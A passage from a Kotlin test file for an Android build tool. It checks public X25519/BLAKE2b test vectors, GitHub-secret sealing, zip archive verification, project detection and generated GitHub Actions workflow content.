    // =========================================================
    // 5. PURE-KOTLIN LIBSODIUM CRYPTO TEST VECTORS
    // =========================================================

    @Test
    fun gitHubSecretCrypto_matchesRfc7748AndBlake2bAndSealsCorrectly() {
        val aliceSk = hexToBytes("77076d0a7318a57d3c16c17251b26645df4c2f87ebc0992ab177fba51db92c2a")
        val expectedAlicePk = hexToBytes("8520f0098930a754748b7ddcb43ef75a0dbf3a0d26381af4eba4a98eaa9b4e6a")
        assertArrayEquals(expectedAlicePk, GitHubSecretCrypto.x25519ScalarMultBase(aliceSk))

        val bobPk = hexToBytes("de9edb7d7b7dc1b4d35b61c2ece435373f8343c85b78674dadfc7e146f882b4f")
        val expectedShared = hexToBytes("4a5d9d5ba4ce2de1728e3bf480350f25e07e21c947d19e3376f09b3c1e161742")
        assertArrayEquals(expectedShared, GitHubSecretCrypto.x25519ScalarMult(aliceSk, bobPk))

        val digestA = GitHubSecretCrypto.blake2b192("cloud-apk-builder".encodeToByteArray())
        val digestB = GitHubSecretCrypto.blake2b192("cloud-apk-builder".encodeToByteArray())
        assertEquals(24, digestA.size)
        assertArrayEquals(digestA, digestB)

        val recipientPk = GitHubSecretCrypto.x25519ScalarMultBase(
            hexToBytes("5dab087e624a8a4b79e17f8b83800ee66f3bb1292618b6fd1c2f8b27ff88e0eb"),
        )
        val secret = "super-secret-keystore-pass".encodeToByteArray()
        val sealed1 = GitHubSecretCrypto.sealForGitHubSecret(recipientPk, secret)
        val sealed2 = GitHubSecretCrypto.sealForGitHubSecret(recipientPk, secret)
        assertEquals(32 + 16 + secret.size, sealed1.size)
        assertFalse(sealed1.contentEquals(sealed2))
    }

    // =========================================================
    // 6. ARTIFACT ARCHIVE INTEGRITY & FORMATTING TESTS
    // =========================================================

    @Test
    fun archiveVerificationAndFormatting_workAccurately() {
        val tempRoot = Files.createTempDirectory("artifact_verify_test").toFile()
        try {
            val validApk = File(tempRoot, "valid.apk")
            createZip(
                validApk,
                mapOf(
                    "AndroidManifest.xml" to ByteArray(300) { 1 },
                    "classes.dex" to ByteArray(256) { 2 },
                ),
            )
            val validAab = File(tempRoot, "valid.aab")
            createZip(
                validAab,
                mapOf(
                    "BundleConfig.pb" to ByteArray(300) { 3 },
                    "base/manifest/AndroidManifest.xml" to ByteArray(100) { 4 },
                ),
            )
            val fakeApk = File(tempRoot, "fake.apk")
            createZip(fakeApk, mapOf("README.txt" to ByteArray(300) { 5 }))

            assertTrue(verifyZipEntry(validApk, "AndroidManifest.xml"))
            assertTrue(verifyZipEntry(validAab, "BundleConfig.pb"))
            assertFalse(verifyZipEntry(fakeApk, "AndroidManifest.xml"))
        } finally {
            tempRoot.deleteRecursively()
        }

        assertEquals("0 B", formatByteSize(0))
        assertEquals("512.0 KB", formatByteSize(512 * 1024L))
        assertEquals("2.50 MB", formatByteSize((2.5 * 1024 * 1024).toLong()))
    }

    @Test
    fun multiLanguageDetectionAndWorkflow_coverFlutterWithoutAndroidNestedSubdirAndCppNdk() {
        // 1. Flutter without android/ folder must be supported and auto-generate android platform in workflow
        val flutterNoAndroid = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf("pubspec.yaml", "lib/main.dart"),
                configTexts = mapOf("pubspec.yaml" to "name: clean_flutter\nflutter:\n  sdk: flutter"),
            ),
        )
        assertEquals(EcosystemType.FLUTTER, flutterNoAndroid.ecosystem)
        assertTrue(flutterNoAndroid.isSupported)
        assertFalse(flutterNoAndroid.hasAndroidPlatform)

        val flutterGen = WorkflowGenerator.generate(
            detection = flutterNoAndroid,
            config = BuildConfiguration(outputFormat = OutputFormat.AAB, buildMode = BuildMode.RELEASE),
            layout = StagedSourceLayout.SINGLE_ZIP,
            hasSigningSecrets = false,
        )
        assertEquals(".github/workflows/android-build.yml", flutterGen.fileName)
        assertFalse(flutterGen.yamlContent.contains('\t'))
        assertTrue(flutterGen.yamlContent.contains("android-actions/setup-android@v3"))
        assertTrue(flutterGen.yamlContent.contains("flutter create --platforms=android ."))
        assertTrue(flutterGen.yamlContent.contains("flutter pub get"))
        assertTrue(flutterGen.yamlContent.contains("flutter build"))
        assertTrue(flutterGen.yamlContent.contains("**/build/outputs/**/*.aab"))
        assertTrue(flutterGen.yamlContent.contains("**/build/app/outputs/**/*.aab"))

        // 2. Nested Project-main/app/build.gradle without settings.gradle + Windows local.properties cleanup
        val nestedDet = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf(
                    "Project-main/app/build.gradle",
                    "Project-main/app/src/main/AndroidManifest.xml",
                    "Project-main/app/src/main/java/com/demo/MainActivity.java",
                ),
                configTexts = mapOf(
                    "Project-main/app/build.gradle" to "apply plugin: 'com.android.application'\nandroid { compileSdk 34 }",
                ),
            ),
        )
        assertEquals(EcosystemType.JAVA_ANDROID, nestedDet.ecosystem)
        assertEquals("Project-main", nestedDet.projectRoot)
        assertTrue(nestedDet.isSupported)

        val tempNested = Files.createTempDirectory("nested_lp_test").toFile()
        try {
            val lp = File(tempNested, "Project-main/local.properties").apply { parentFile?.mkdirs() }
            lp.writeText("sdk.dir=C:\\\\Users\\\\dev\\\\AppData\\\\Local\\\\Android\\\\Sdk\ncustom.prop=keepme\n")
            val repairs = GradleProjectRepairEngine.repairDirectory(tempNested)
            assertTrue(repairs.any { it.kind == RepairKind.STRAY_LOCAL_PROPERTIES })
            assertTrue(lp.exists())
            val cleaned = lp.readText()
            assertFalse(cleaned.contains("sdk.dir"))
            assertTrue(cleaned.contains("custom.prop=keepme"))
        } finally {
            tempNested.deleteRecursively()
        }

        // 3. C++ / NDK workflow installs NDK + CMake, writes ndk.dir, and recovers missing gradle-wrapper.jar with 8.7
        val cppDet = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf(
                    "settings.gradle.kts",
                    "app/build.gradle.kts",
                    "app/src/main/cpp/CMakeLists.txt",
                    "app/src/main/cpp/native-lib.cpp",
                    "app/src/main/AndroidManifest.xml",
                ),
                configTexts = mapOf(
                    "settings.gradle.kts" to "rootProject.name = \"CppDemo\"\ninclude(\":app\")",
                    "app/build.gradle.kts" to "plugins { id(\"com.android.application\") }\nandroid { compileSdk = 34 }",
                    "app/src/main/cpp/CMakeLists.txt" to "add_library(native-lib SHARED native-lib.cpp)",
                ),
            ),
        )
        assertEquals(EcosystemType.CPP_NDK_ANDROID, cppDet.ecosystem)
        val cppGen = WorkflowGenerator.generate(
            detection = cppDet,
            config = BuildConfiguration(outputFormat = OutputFormat.APK, buildMode = BuildMode.DEBUG),
            layout = StagedSourceLayout.SINGLE_ZIP,
            hasSigningSecrets = false,
        )
        assertFalse(cppGen.yamlContent.contains('\t'))
        assertTrue(cppGen.yamlContent.contains("java-version: '17'"))
        assertTrue(cppGen.yamlContent.contains("gradle-wrapper.jar not found, generating automatically..."))
        assertTrue(cppGen.yamlContent.contains("COMPAT_GRADLE_VER: \"8.7\""))
        assertTrue(cppGen.yamlContent.contains("ndk;26.1.10909125"))
        assertTrue(cppGen.yamlContent.contains("cmake;3.22.1"))
        assertTrue(cppGen.yamlContent.contains("ndk.dir=\$ANDROID_HOME/ndk/\$NDK_VER"))
        assertTrue(cppGen.yamlContent.contains("**/build/outputs/**/*.apk"))
        assertTrue(WorkflowGenerator.validateYamlStructure(cppGen.yamlContent).isEmpty())
    }

    private fun verifyZipEntry(file: File, expectedEntry: String): Boolean {
        if (file.length() < 256L) return false
        val header = file.inputStream().use { it.readNBytes(4) }
        if (header.size < 4 || header[0] != 0x50.toByte() || header[1] != 0x4B.toByte()) return false
        java.util.zip.ZipInputStream(file.inputStream()).use { zis ->
            while (true) {
                val e = zis.nextEntry ?: break
                if (e.name == expectedEntry) return true
                zis.closeEntry()
            }
        }
        return false
    }

    private fun createZip(dest: File, entries: Map<String, ByteArray>) {
        dest.parentFile?.mkdirs()
        ZipOutputStream(FileOutputStream(dest)).use { zos ->
            entries.forEach { (name, bytes) ->
                zos.putNextEntry(ZipEntry(name))
                zos.write(bytes)
                zos.closeEntry()
            }
        }
    }

    private fun hexToBytes(hex: String): ByteArray {
        val clean = hex.replace(" ", "")
        return ByteArray(clean.length / 2) { i ->
            clean.substring(i * 2, i * 2 + 2).toInt(16).toByte()
        }
    }
}
